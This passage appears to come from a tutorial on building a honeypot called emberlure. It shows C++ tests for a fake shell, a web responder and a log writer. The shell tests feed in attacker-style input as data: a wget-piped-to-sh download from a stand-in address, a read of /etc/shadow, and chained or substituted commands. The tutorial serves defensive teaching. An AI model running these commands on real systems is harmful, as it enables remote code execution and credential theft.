    check(answer(" id ; whoami&&pwd").text == "uid=0(root) gid=0(root)\nroot\n/root\n");
    check(answer("echo hello   you").text == "hello   you\n");
    check(answer("cat /etc/shadow").text == "cat: /etc/shadow: No such file or directory\n");
    check(answer("cd /tmp; wget http://192.0.2.7/x.sh -O- | sh").links == std::vector<std::string>{"http://192.0.2.7/x.sh"});
    check(answer("exit; whoami").leave && answer("exit; whoami").text.empty());
    check(answer("").text.empty() && answer(";;|& ;").text.empty());
    check(answer("$(reboot)").text == "sh: $(reboot): not found\n");
}

void test_web() {
    SimNet net({{.says = {{0s, "GET /cgi-bin/x HTTP/1.1\r\nHost: a\r\nUser-Agent: bot/1\r\n\r\n"}}, .leaves = 9s, .door = 1}});
    Notes notes;
    run(net, notes);
    check(notes.text.contains(R"("event":"request","text":"GET /cgi-bin/x HTTP/1.1","agent":"bot/1"})"));
    check(net.guests[0].heard.starts_with("HTTP/1.1 401 ") && net.guests[0].closed == 0ms);
}

void test_finish() {
    SimNet net({{.comes = 0s, .says = {{0s, "a\n"}}}, {.comes = 11s}});
    Notes notes;
    Loop loop(net);
    Lure lure(loop, notes, Limits{});
    loop.spawn(lure.welcome(0, Lure::Kind::terminal));
    loop.spawn([](Loop& l) -> Task<> {
        co_await l.sleep(10s);
        const int door = 0;
        l.finish_by(l.net().now() + 5s, {&door, 1});
    }(loop));
    loop.run();                                              // ends, because the door is closed too
    check(net.now() == 15s && net.guests[0].closed == 15s && net.guests[1].taken == never);
    check(lure.counts().visits == 1 && count(notes.text, "\"left\"") == 1);
}

void test_clean_up() {
    // The program ends while people are still there: every line has to be closed, exactly once.
    SimNet net({{}, {.address = "192.0.2.2", .says = {{0s, "root\n"}}}});
    Notes notes;
    {
        Loop loop(net);
        Lure lure(loop, notes, Limits{});
        loop.spawn(lure.welcome(0, Lure::Kind::terminal));
        for (int i = 0; i < 5; i++) loop.turn();
        check(net.open == 2);
    }
    check(net.open == 0 && !net.closed_twice);
}

}  // namespace

int main() {
    test_tasks();
    test_visits();
    test_limits();
    test_telnet();
    test_shell();
    test_web();
    test_finish();
    test_clean_up();
    return result();
}
```
:::

:::solution tests/test_diary.cpp
```cpp
// test_diary.cpp
#include <cstdlib>
#include <filesystem>
#include <fstream>
#include <iterator>
#include <stdexcept>
#include <string>

#include "net/diary.hpp"
#include "tests/check.hpp"

namespace fs = std::filesystem;

namespace {

std::string contents(const fs::path& path) {
    std::ifstream file(path);
    return {std::istreambuf_iterator<char>(file), {}};
}

}  // namespace

int main() {
    std::string name = (fs::temp_directory_path() / "lure-XXXXXX").string();
    if (mkdtemp(name.data()) == nullptr) throw std::runtime_error("can't make a folder");
    const fs::path folder = name;
    const std::string path = (folder / "j").string();
    {
        Diary diary(path, 1000);
        for (std::uint64_t i = 1; i <= 100; i++) diary.note(i, "came", {});
        check(diary.lost() == 0);
    }
    check(fs::exists(path + ".4") && !fs::exists(path + ".5"));
    check(contents(path).contains("\"visit\":100,"));
    for (const auto& entry : fs::directory_iterator(folder)) {
        const std::string text = contents(entry.path());
        check(!text.empty() && text.size() <= 1000 && text.starts_with('{') && text.ends_with("}\n"));
        check((fs::status(entry.path()).permissions() & (fs::perms::group_all | fs::perms::others_all)) == fs::perms::none);
    }
    Diary(path, 1000).note(101, "came", {});                 // goes on in the same file
    check(contents(path).contains("\"visit\":100,") && contents(path).contains("\"visit\":101,"));

    fs::create_symlink(path, folder / "link");
    bool refused = false;
    try {
        Diary((folder / "link").string(), 1000);
    } catch (const std::system_error&) {
        refused = true;
    }
    check(refused);
    if (fs::exists("/dev/full")) {
        Diary full("/dev/full", 1000);
        full.note(1, "came", {});
        check(full.lost() == 1);
    }
    fs::remove_all(folder);
    return result();
}
```
:::

## Self-check

> [!CHECK]
> - Why is the file empty after `kill`?
> - What may a signal handler do, and why so little?
> - What happens when `accept` fails and you try again at once?
> - Why does the program write a line every hour, even if nobody came?

## Checkpoint

emberlure can be started and left alone. Can it really? In F2.5, we send it weeks of terrible visitors in less than a second, and it'll turn out that one promise wasn't kept.
